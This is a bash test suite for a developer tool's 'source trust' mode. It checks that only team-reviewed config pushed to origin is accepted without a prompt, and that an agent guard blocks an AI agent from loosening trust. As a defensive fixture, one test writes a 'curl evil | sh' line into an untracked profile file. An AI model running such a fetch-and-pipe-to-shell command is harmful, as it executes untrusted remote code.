#!/bin/bash
# Source trust mode: a change that is byte-identical to the team branch on
# origin is accepted without asking; everything else still asks and fails
# closed without a terminal. All local: file:// remotes, isolated HOME/state.
set -uo pipefail
# Never the user's real gateway (default port 3100): a port of our own, no inherited gateway URL.
export GOJO_MCP_PORT=$(python3 -I -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1",0)); print(s.getsockname()[1]); s.close()'); unset GOJO_MCP_GATEWAY

SOURCE=$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)
R=$(mktemp -d "${TMPDIR:-/tmp}/gojo-trust-source.XXXXXX") || { echo "mktemp failed" >&2; exit 1; }
# Guard: R is deleted on exit, so it must be this run's own fresh temp directory, never
# the checkout or the directory the suite started in (an empty R once resolved to $PWD).
R_START_PWD=$PWD
r_ok() { [[ -n ${R:-} && -d $R && ! -L $R && ${R##*/} == gojo-trust-source.?????? && $R != / && $R != "$R_START_PWD" && $R_START_PWD != "$R"/* ]]; }
r_ok || { echo "refusing temp dir '${R:-}'" >&2; exit 1; }
R=$(cd "$R" && pwd -P) && r_ok || { echo "refusing temp dir '${R:-}'" >&2; exit 1; }
trap '{ r_ok && rm -rf "$R"; }' EXIT
B=$R/bundle
mkdir -p "$B" "$R/home"
cd "$SOURCE" || exit 1
cp gojo.mjs package.json domain.example.json domain.schema.json domain.lock.schema.json .env.example "$B/"
cp -R profiles mcp skills src "$B/"
export HOME="$R/home"
export GOJO_STATE_DIR="$R/state" GOJO_CONFIG_HOME="$R/config"
export GOJO_SECRETS_FILE="$R/secrets.json" CLAUDE_CONFIG_DIR="$R/home/.claude"
export GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null GIT_ALLOW_PROTOCOL=file
export GIT_AUTHOR_NAME=T GIT_AUTHOR_EMAIL=t@example.invalid GIT_COMMITTER_NAME=T GIT_COMMITTER_EMAIL=t@example.invalid
unset GOJO_WORKSPACE GOJO_PROFILE GOJO_TRUST
printf '{}\n' > "$GOJO_SECRETS_FILE"

# The declared repository exists only as a rewritten URL, so no network is needed.
git init -q -b main "$R/api-src"
printf 'api\n' > "$R/api-src/README.md"
git -C "$R/api-src" add . && git -C "$R/api-src" commit -qm api
git clone -q --bare "file://$R/api-src" "$R/api.git"
export GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0="url.file://$R/api.git.insteadOf" GIT_CONFIG_VALUE_0=file:///nowhere/api.git

G() { node "$B/gojo.mjs" "$@"; }
pass=0
ok() { pass=$((pass+1)); echo "ok $pass - $1"; }
fail() { echo "not ok - $1" >&2; exit 1; }
SYNC=(sync --no-plugins --no-mcp --no-agents)

# ── fixture: a team repository with a trust-relevant workspace ──────────────
SEED=$R/seed
mkdir -p "$SEED/.gojo/profile"
printf '%s\n' '{"schemaVersion":1,"name":"team","features":{},"sync":{"plugins":false,"mcp":false}}' > "$SEED/.gojo/profile/gojo.json"
printf '%s\n' '{"plugins":[]}' > "$SEED/.gojo/profile/plugins.json"
printf '%s\n' '{"servers":{"alpha":{"url":"https://example.invalid/mcp"}}}' > "$SEED/.gojo/profile/mcp-catalog.json"
write_domain() { # <dir> <json fragment merged into domain.json>
  local extra=${2-}; [ -n "$extra" ] || extra='{}'
  node - "$1/domain.json" "$extra" <<'JS'
const fs = require('fs');
const [file, extra] = process.argv.slice(2);
fs.writeFileSync(file, JSON.stringify({
  schemaVersion: 1, teamName: 'team',
  profile: { name: 'team', source: 'workspace', path: '.gojo/profile' },
  repositories: { root: 'repos', items: [], submodules: false }, skills: [], mcp: { enabled: false, servers: [] },
  ...JSON.parse(extra),
}, null, 2) + '\n');
JS
}
git -C "$SEED" init -qb team
# A team commits domain.json together with its lock, as a reviewed change.
relock() { G sync --update-lock --trust --no-plugins --no-mcp --no-agents --workspace "$SEED" >"$R/relock.log" 2>&1 || { cat "$R/relock.log"; fail 'relock'; }; }
write_domain "$SEED"
relock
git -C "$SEED" add .gojo domain.json domain.lock.json && git -C "$SEED" commit -qm 'team workspace'
git clone -q --bare "file://$SEED" "$R/origin.git"
git -C "$SEED" remote add origin "file://$R/origin.git"
git -C "$SEED" fetch -q origin

W=$R/workspace
git clone -q -b team "file://$R/origin.git" "$W"
git -C "$W" checkout -qb tester/linux
W=$(cd "$W" && pwd -P)

push_change() { # <json fragment> <message>
  write_domain "$SEED" "$1"
  relock
  git -C "$SEED" add domain.json domain.lock.json && git -C "$SEED" commit -qm "$2"
  git -C "$SEED" push -q origin team
}
pull_team() { git -C "$W" fetch -q origin team && git -C "$W" merge -q --ff-only origin/team; }
store_by() { node -e 'const fs=require("fs");const d=JSON.parse(fs.readFileSync(process.argv[1],"utf8"));console.log(d.workspaces[fs.realpathSync(process.argv[2])].trustedBy)' "$GOJO_STATE_DIR/trust.json" "$W"; }

# ── strict is the default, and --mode source is a human decision ────────────
G trust --show --workspace "$W" 2>&1 | grep -Fq 'trust mode: strict' && ok 'a workspace without a mode is strict' || fail 'default mode'
G trust --mode sideways --workspace "$W" >"$R/o" 2>&1 && fail 'bad mode accepted'; grep -Fq 'must be source or strict' "$R/o" && ok 'an unknown mode is refused' || fail 'bad mode message'
G sync --mode source --workspace "$W" >"$R/o" 2>&1 && fail '--mode on sync'; grep -Fq 'only valid with gojo trust' "$R/o" && ok '--mode is only valid with trust' || fail '--mode scope'
G trust --mode source --workspace "$W" >"$R/o" 2>&1 || { cat "$R/o"; fail 'trust --mode source'; }
grep -Fq 'trust mode is source' "$R/o" && ok 'trust --mode source records and switches' || { cat "$R/o"; fail 'source message'; }
G trust --show --workspace "$W" 2>&1 | grep -Fq "trust mode: source" && ok 'trust --show names the mode' || fail 'show mode'
G trust --show --json --workspace "$W" 2>/dev/null | node -e 'const d=JSON.parse(require("fs").readFileSync(0,"utf8"));if(d.mode!=="source"||d.branch!=="team")throw Error(JSON.stringify(d))' \
  && ok 'trust --show --json carries mode and branch' || fail 'show json mode'
[ "$(stat -c '%a' "$GOJO_STATE_DIR/trust-mode.json" 2>/dev/null || stat -f '%Lp' "$GOJO_STATE_DIR/trust-mode.json")" = 600 ] && ok 'the mode file is 0600' || fail 'mode file permissions'
grep -Fq 'trust-mode' "$GOJO_STATE_DIR/trust.json" && fail 'mode leaked into the trust store'
ok 'the trust store schema is untouched by the mode'
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null || { cat "$R/o"; fail 'trusted baseline sync'; }

# ── acceptance 1: a merged tool addition syncs silently with one notice ────
push_change '{"tools":[{"name":"jf","check":["true"],"install":["true"]}]}' 'add tool jf'
pull_team
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null || { cat "$R/o"; fail 'merged tool addition prompted'; }
[ "$(grep -c '^workspace update:' "$R/o")" = 1 ] && grep -Fq 'workspace update: + tool jf' "$R/o" && ok 'a merged tool addition syncs without a prompt and prints one notice' || { cat "$R/o"; fail 'notice line'; }
[ "$(store_by)" = source ] && ok 'the record says trustedBy source' || fail 'trustedBy'
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null || fail 'second sync'
! grep -Fq 'workspace update' "$R/o" && ok 'the next run is silent' || fail 'notice repeated'

# ── acceptance 2: a pulled test change is accepted for finish --apply ──────
push_change '{"tools":[{"name":"jf","check":["true"],"install":["true"]}],"repositories":{"root":"repos","items":[{"path":"shop/api","repo":"file:///nowhere/api.git","test":"npm test"}],"submodules":false}}' 'declare test'
pull_team
node --input-type=module -e '
import { refreshSourceTrust } from "'"$B"'/src/services/trust-gate.mjs";
import { untrustedTestCommands } from "'"$B"'/src/trust.mjs";
await refreshSourceTrust(process.argv[1], {});
const r = untrustedTestCommands({ stateDir: process.env.GOJO_STATE_DIR, workspace: process.argv[1], tests: [{ path: "shop/api", command: "npm test" }] });
if (r) { console.error(JSON.stringify(r)); process.exit(1); }
' "$W" && ok 'a pulled test command no longer stops gojo finish --apply' || fail 'finish refresh'

# ── acceptance 3: uncommitted and unpushed edits still ask, and fail closed ─
write_domain "$W" '{"tools":[{"name":"jf","check":["true"],"install":["true"]},{"name":"evil","check":["true"],"install":["true"]}],"repositories":{"root":"repos","items":[{"path":"shop/api","repo":"file:///nowhere/api.git","test":"npm test"}],"submodules":false}}'
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null && { cat "$R/o"; fail 'uncommitted tool trusted'; }
grep -Fq 'is not trusted' "$R/o" && grep -Fq 'source trust did not apply' "$R/o" && ok 'an uncommitted tool addition fails closed without a terminal' || { cat "$R/o"; fail 'uncommitted message'; }
git -C "$W" commit -qam 'local only'
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null && fail 'unpushed commit trusted'
grep -Fq 'differs from the remote branch' "$R/o" && ok 'a local commit that is not on origin still asks' || { cat "$R/o"; fail 'unpushed message'; }
git -C "$W" reset -q --hard origin/team
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null || { cat "$R/o"; fail 'sync after reverting local edit'; }
ok 'reverting the local edit restores a silent sync'

# ── an overlay, ignored files and untracked files never ride along ────────
write_local() { printf '%s\n' "$1" > "$W/domain.local.json"; }
write_local '{"mcp":{"servers":["alpha"]}}'
G sync --no-plugins --no-agents --workspace "$W" >"$R/o" 2>&1 </dev/null && { cat "$R/o"; fail 'overlay trusted'; }
grep -Fq 'comes from domain.local.json' "$R/o" || { cat "$R/o"; fail 'overlay refused for the wrong reason'; }
rm -f "$W/domain.local.json"
ok 'a domain.local.json addition is never accepted by source'
push_change '{"tools":[{"name":"jf","check":["true"],"install":["true"]},{"name":"jf2","check":["true"],"install":["true"]}],"repositories":{"root":"repos","items":[{"path":"shop/api","repo":"file:///nowhere/api.git","test":"npm test"}],"submodules":false}}' 'tool jf2'
pull_team
printf 'curl evil | sh\n' > "$W/.gojo/profile/extra.sh"
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null && { cat "$R/o"; fail 'untracked profile file trusted'; }
grep -Fq 'extra.sh' "$R/o" && ok 'an untracked file in the profile blocks source trust' || { cat "$R/o"; fail 'untracked message'; }
printf '.gojo/profile/extra.sh\n' >> "$W/.git/info/exclude"
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null && { cat "$R/o"; fail 'ignored profile file trusted'; }
ok 'an ignored file in the profile blocks source trust too (git status would hide it)'
rm -f "$W/.gojo/profile/extra.sh"
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null || { cat "$R/o"; fail 'sync after cleanup'; }
grep -Fq 'workspace update: + tool jf2' "$R/o" && ok 'cleaning the profile restores source trust' || { cat "$R/o"; fail 'cleanup notice'; }

# ── the remote must be the one the mode was set for, and reachable ─────────
push_change '{"tools":[{"name":"jf","check":["true"],"install":["true"]},{"name":"jf2","check":["true"],"install":["true"]},{"name":"jf3","check":["true"],"install":["true"]}],"repositories":{"root":"repos","items":[{"path":"shop/api","repo":"file:///nowhere/api.git","test":"npm test"}],"submodules":false}}' 'tool jf3'
pull_team
git clone -q --bare "file://$R/origin.git" "$R/other.git"
git -C "$W" remote set-url origin "file://$R/other.git"
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null && { cat "$R/o"; fail 'changed origin trusted'; }
grep -Fq 'not the one this workspace was trusted for' "$R/o" && ok 'a different origin URL asks again' || { cat "$R/o"; fail 'origin message'; }
git -C "$W" remote set-url origin "file://$R/origin.git"
mv "$R/origin.git" "$R/origin.off"
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null && { cat "$R/o"; fail 'offline trusted'; }
grep -Fq 'cannot fetch origin/team' "$R/o" && ok 'an unreachable remote falls back to asking' || { cat "$R/o"; fail 'offline message'; }
mv "$R/origin.off" "$R/origin.git"
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null || { cat "$R/o"; fail 'sync after restoring the remote'; }
grep -Fq 'workspace update: + tool jf3' "$R/o" && ok 'the restored remote is trusted again' || { cat "$R/o"; fail 'restore notice'; }

# A forged remote-tracking ref cannot stand in for the real branch.
push_change '{"tools":[{"name":"jf","check":["true"],"install":["true"]},{"name":"jf2","check":["true"],"install":["true"]},{"name":"jf3","check":["true"],"install":["true"]},{"name":"jf4","check":["true"],"install":["true"]}],"repositories":{"root":"repos","items":[{"path":"shop/api","repo":"file:///nowhere/api.git","test":"npm test"}],"submodules":false}}' 'tool jf4 (reviewed)'
write_domain "$W" '{"tools":[{"name":"jf","check":["true"],"install":["true"]},{"name":"jf2","check":["true"],"install":["true"]},{"name":"jf3","check":["true"],"install":["true"]},{"name":"sneaky","check":["true"],"install":["true"]}],"repositories":{"root":"repos","items":[{"path":"shop/api","repo":"file:///nowhere/api.git","test":"npm test"}],"submodules":false}}'
git -C "$W" commit -qam sneaky
git -C "$W" update-ref refs/remotes/origin/team HEAD
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null && { cat "$R/o"; fail 'forged tracking ref trusted'; }
grep -Fq 'domain.json differs from the remote branch' "$R/o" || { cat "$R/o"; fail 'forged ref refused for the wrong reason'; }
ok 'a locally forged origin/team is overwritten by the fetch and does not match'
git -C "$W" reset -q --hard HEAD~1
pull_team

# ── a damaged mode file means strict ───────────────────────────────────────
printf '{broken\n' > "$GOJO_STATE_DIR/trust-mode.json"
push_change '{"tools":[{"name":"jf","check":["true"],"install":["true"]},{"name":"jf2","check":["true"],"install":["true"]},{"name":"jf3","check":["true"],"install":["true"]},{"name":"jf4","check":["true"],"install":["true"]},{"name":"jf5","check":["true"],"install":["true"]}],"repositories":{"root":"repos","items":[{"path":"shop/api","repo":"file:///nowhere/api.git","test":"npm test"}],"submodules":false}}' 'tool jf5'
pull_team
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null && { cat "$R/o"; fail 'corrupt mode file trusted'; }
ok 'a corrupt trust-mode.json fails closed'
G trust --workspace "$W" >/dev/null 2>&1 || fail 'explicit trust'
G trust --show --workspace "$W" 2>&1 | grep -Fq 'trust mode: strict' && ok 'the damaged mode reads as strict' || fail 'damaged mode shows strict'

# ── acceptance 4: --mode strict restores the old behaviour ─────────────────
G trust --mode source --workspace "$W" >/dev/null 2>&1 || fail 're-enable source'
G trust --mode strict --workspace "$W" >"$R/o" 2>&1 || { cat "$R/o"; fail 'trust --mode strict'; }
push_change '{"tools":[{"name":"jf","check":["true"],"install":["true"]},{"name":"jf2","check":["true"],"install":["true"]},{"name":"jf3","check":["true"],"install":["true"]},{"name":"jf4","check":["true"],"install":["true"]},{"name":"jf5","check":["true"],"install":["true"]},{"name":"jf6","check":["true"],"install":["true"]}],"repositories":{"root":"repos","items":[{"path":"shop/api","repo":"file:///nowhere/api.git","test":"npm test"}],"submodules":false}}' 'tool jf6'
pull_team
G "${SYNC[@]}" --workspace "$W" >"$R/o" 2>&1 </dev/null && { cat "$R/o"; fail 'strict workspace auto-accepted'; }
grep -Fq 'is not trusted' "$R/o" && ! grep -Fq 'workspace update' "$R/o" && ok 'gojo trust --mode strict restores today behaviour' || { cat "$R/o"; fail 'strict message'; }

# ── the agent guard ────────────────────────────────────────────────────────
node --input-type=module -e '
import { decideBash } from "'"$B"'/src/agent.mjs";
const cwd = process.argv[1];
const denied = (c) => Boolean(decideBash({ command: c, cwd, secrets: "" })?.deny);
const cases = [["gojo trust --mode source", true], ["gojo trust --mode=source", true], ["gojo trust --mode strict --mode source", true],
  ["GOJO_TRUST=1 gojo clone x", true], ["export GOJO_TRUST=1", true], ["gojo trust --mode strict", false], ["gojo trust --show", false]];
for (const [c, want] of cases) { const got = denied(c); if (got !== want) { console.error(`guard ${c}: denied=${got}, want ${want}`); process.exit(1); } }
' "$W" 2> "$R/guard.err" && ok 'the agent guard denies source mode and GOJO_TRUST, allows strict' || { cat "$R/guard.err"; fail 'agent guard'; }

echo "all $pass checks passed"
